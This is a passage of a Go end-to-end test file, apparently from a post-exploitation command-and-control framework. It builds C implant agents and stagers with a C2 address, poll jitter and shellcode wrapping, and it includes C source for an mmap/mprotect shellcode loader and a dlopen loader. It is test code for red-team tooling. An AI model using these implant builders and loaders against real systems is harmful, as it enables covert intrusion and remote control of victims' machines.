	// port after the subtest, which makes a multi-format run interfere with
	// itself.
	conn, _, cancel, err := client.ConnectMsgTun()
	if err != nil {
		t.Fatalf("connect operator message tunnel: %v", err)
	}
	t.Cleanup(func() {
		cancel()
		_ = conn.Close()
		if network.OperatorServer != nil {
			_ = network.OperatorServer.Shutdown(context.Background())
		}
		network.OperatorServer = nil
		network.OperatorServerCtx = nil
		network.OperatorServerCancel = nil
	})

	var writeMu sync.Mutex
	send := func(msg *def.OperatorMsg) error {
		writeMu.Lock()
		defer writeMu.Unlock()
		return cbor.NewEncoder(conn).Encode(msg)
	}

	go func() {
		dec := cbor.NewDecoder(conn)
		for {
			var msg def.OperatorMsg
			if err := dec.Decode(&msg); err != nil {
				return
			}
			if testFTPRelayMessage(msg.Tag, msg.Response) {
				continue
			}
			if !strings.HasPrefix(msg.Tag, def.TagWWWRelayRequestPrefix) {
				continue
			}
			streamID := strings.TrimPrefix(msg.Tag, def.TagWWWRelayRequestPrefix)
			logging.Debugf("operator: www relay request %q", streamID)
			go func() {
				// Only files this operator registered for an agent are served,
				// like serveWWWRelay.
				val, found := network.WWWDownloads.Load(network.LocalWWWDownloadKey(filepath.Base(streamID)))
				if !found {
					logging.Warningf("operator: refusing unregistered download %q", streamID)
					_ = send(&def.OperatorMsg{Tag: def.TagWWWRelayErrorPrefix + streamID, Response: []byte("unregistered download")})
					return
				}
				dl, _ := val.(*network.WWWDownload)
				defer func() {
					network.WWWDownloads.Delete(network.LocalWWWDownloadKey(filepath.Base(streamID)))
					if dl != nil && dl.Transient {
						_ = os.Remove(filepath.Join(paths.WWWRoot, dl.Name))
					}
				}()
				data, err := os.ReadFile(filepath.Join(paths.WWWRoot, filepath.Base(streamID)))
				if err != nil {
					_ = send(&def.OperatorMsg{Tag: def.TagWWWRelayErrorPrefix + streamID, Response: []byte(err.Error())})
					return
				}
				// Chunk like serveWWWRelay: one operator message per 64 KiB, so a
				// large body stays inside the tunnel frame limit.
				const chunkSize = 64 * 1024
				for off := 0; off < len(data); off += chunkSize {
					end := min(off+chunkSize, len(data))
					if err := send(&def.OperatorMsg{Tag: def.TagWWWRelayDataPrefix + streamID, Response: data[off:end]}); err != nil {
						logging.Warningf("www relay send: %v", err)
						return
					}
				}
				_ = send(&def.OperatorMsg{Tag: def.TagWWWRelayDonePrefix + streamID})
			}()
		}
	}()
}

// buildCAgent builds core/c_agent's reference agent in the requested format
// with the encrypted CBOR config and magic string rendered as a C translation
// unit (lib/cagent), and returns the argv that launches it. Nothing is patched
// after linking: the Makefile compiles the exact config for this target. A
// shellcode build is a malasada raw PIC blob, so it is launched through a tiny
// mmap loader (buildPICLoader).
func buildCAgent(t *testing.T, tmpDir, format string) []string {
	t.Helper()
	res := buildCAgentResult(t, tmpDir, format, false)
	if format == "shellcode" {
		return []string{buildPICLoader(t, tmpDir), res.OutputFile}
	}
	return []string{res.OutputFile}
}

// buildCAgentResult builds the C agent and returns the artifact metadata. The
// stager flag is set for agents that will be loaded by stager_linux so they
// cooperate with its sleep mask and identity hand-over.
func buildCAgentResult(t *testing.T, tmpDir, format string, stager bool) *builder.BuildAgentResult {
	t.Helper()
	coreDir, err := filepath.Abs(filepath.Join("..", "..", ".."))
	if err != nil {
		t.Fatalf("resolve core dir: %v", err)
	}
	live.EmpDataDir = coreDir
	live.EmpWorkSpace = tmpDir
	ccAddr := "127.0.0.1"
	libc := cAgentTestLibc()
	// auto resolves __libc_dlopen_mode then falls back to dlopen, so a glibc
	// agent built on a modern host can still load libcrypto. musl only exports
	// the public names.
	dynload := "auto"
	if libc == "musl" {
		dynload = "public"
	}
	// Keep the poll window short in tests; the production default is 60s.
	pollInterval, jitter := 5, 20
	res, err := builder.GenerateCAgentWorkflow(
		builder.AgentConfig{
			CCAddress:    &ccAddr,
			IsStager:     stager,
			PollInterval: &pollInterval,
			Jitter:       &jitter,
		},
		// Pin the oldest supported glibc ABI so the test agent runs on any host,
		// not only on the machine that built it.
		builder.CAgentProviders{
			Dynload: dynload, Glibc: "2.17", Format: format, Libc: libc,
			Crypto: "mbedtls", Gzip: "miniz", Transport: "http_raw",
		},
		func(u string) (string, error) { return signUUID(u, transport.CaKeyFile) },
	)
	if err != nil {
		t.Fatalf("GenerateCAgentWorkflow(%s): %v", format, err)
	}
	if format == "shellcode" {
		payloadPath := strings.TrimSuffix(res.OutputFile, ".so") + ".bin"
		producerDir := filepath.Join("..", "..", "malasada")
		buildLog, wrapErr := modules.BuildLocalModuleAt(producerDir, "malasada", map[string]string{
			"input": res.OutputFile, "output": payloadPath, "call-export": "main", "compress": "on",
		})
		if wrapErr != nil {
			t.Fatalf("malasada producer failed: %v\n%s", wrapErr, buildLog)
		}
		res.OutputFile = payloadPath
	}
	return res
}

// buildLocalStager builds stager_linux with the C agent PIC embedded, rather
// than downloaded, and returns the argv that launches the selected stager
// format (raw PIC, hosted executable or shared object).
func buildLocalStager(t *testing.T, tmpDir, picPath, stagerFormat string) []string {
	t.Helper()
	stagerDir, err := filepath.Abs("..")
	if err != nil {
		t.Fatalf("resolve stager dir: %v", err)
	}
	build := exec.Command("./build.sh",
		"--format", stagerFormat,
		"--dynload-mode", "auto",
		"--agent-pic", picPath)
	build.Dir = stagerDir
	build.Env = append(os.Environ(), "CGO_ENABLED=0")
	if out, buildErr := build.CombinedOutput(); buildErr != nil {
		t.Fatalf("build local stager (%s): %v\n%s", stagerFormat, buildErr, out)
	}

	artifact := "stager.bin"
	launcher := ""
	switch stagerFormat {
	case "executable":
		artifact = "stager"
	case "so":
		artifact = "stager.so"
		launcher = buildSOStagerLoader(t, tmpDir)
	default:
		launcher = buildPICLoader(t, tmpDir)
	}
	data, err := os.ReadFile(filepath.Join(stagerDir, artifact))
	if err != nil {
		t.Fatalf("read local stager %s: %v", artifact, err)
	}
	outPath := filepath.Join(tmpDir, "stager-local-"+filepath.Base(artifact))
	if err := os.WriteFile(outPath, data, 0o755); err != nil {
		t.Fatalf("copy local stager: %v", err)
	}
	if launcher == "" {
		return []string{outPath}
	}
	return []string{launcher, outPath}
}

// buildSOStagerLoader builds the dlopen launcher for a stager shared object.
func buildSOStagerLoader(t *testing.T, dir string) string {
	t.Helper()
	src := filepath.Join(dir, "so_loader.c")
	code := `#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdio.h>
int main(int argc, char **argv) {
  if (argc < 2) {
    fprintf(stderr, "usage: %s <stager.so>\n", argv[0]);
    return 2;
  }
  void *h = dlopen(argv[1], RTLD_NOW);
  if (!h) {
    fprintf(stderr, "dlopen: %s\n", dlerror());
    return 2;
  }
  int (*entry)(void) = (int (*)(void))dlsym(h, "main");
  if (!entry) {
    fprintf(stderr, "dlsym(main): %s\n", dlerror());
    return 2;
  }
  return entry();
}
`
	if err := os.WriteFile(src, []byte(code), 0o600); err != nil {
		t.Fatalf("write so loader: %v", err)
	}
	out := filepath.Join(dir, "so_loader")
	build := exec.Command("zig", "cc", "-O2", "-o", out, src, "-ldl")
	if buildOut, err := build.CombinedOutput(); err != nil {
		t.Fatalf("build so loader: %v\n%s", err, buildOut)
	}
	return out
}

// cAgentTestLibc is the C library the e2e links the agent (and its BOF modules)
// against. Empty keeps the Makefile default (glibc); CI sets
// EMP3R0R_CAGENT_LIBC=musl to run the whole test on an Alpine host.
func cAgentTestLibc() string { return os.Getenv("EMP3R0R_CAGENT_LIBC") }

// picLoaderSource maps a malasada raw PIC blob executable and enters it. The
// blob carries malasada's own stage0, which maps the wrapped payload and jumps
// to it, so the loader only has to map the blob RX and call it.
const picLoaderSource = `#define _GNU_SOURCE
#include <fcntl.h>
#include <stdio.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>

int main(int argc, char **argv) {
  if (argc < 2) {
    fprintf(stderr, "usage: %s <pic.bin>\n", argv[0]);
    return 2;
  }
  int fd = open(argv[1], O_RDONLY);
  if (fd < 0) {
    perror("open");
    return 2;
  }
  struct stat st;
  if (fstat(fd, &st) != 0) {
    perror("fstat");
    return 2;
  }
  void *p = mmap(NULL, (size_t)st.st_size, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (p == MAP_FAILED) {
    perror("mmap");
    return 2;
  }
  if (read(fd, p, (size_t)st.st_size) != st.st_size) {
    perror("read");
    return 2;
  }
  if (mprotect(p, (size_t)st.st_size, PROT_READ | PROT_EXEC) != 0) {
    perror("mprotect");
    return 2;
  }
  ((void (*)(void))p)();
  return 0;
}
`

// buildPICLoader compiles the raw-PIC launcher and returns its path.
func buildPICLoader(t *testing.T, dir string) string {
	t.Helper()
	src := filepath.Join(dir, "pic_loader.c")
	if err := os.WriteFile(src, []byte(picLoaderSource), 0o600); err != nil {
		t.Fatalf("write pic loader: %v", err)
	}
	out := filepath.Join(dir, "pic_loader")
	build := exec.Command("zig", "cc", "-O2", "-o", out, src)
	if buildOut, err := build.CombinedOutput(); err != nil {
		t.Fatalf("build pic loader: %v\n%s", err, buildOut)
	}
	return out
}
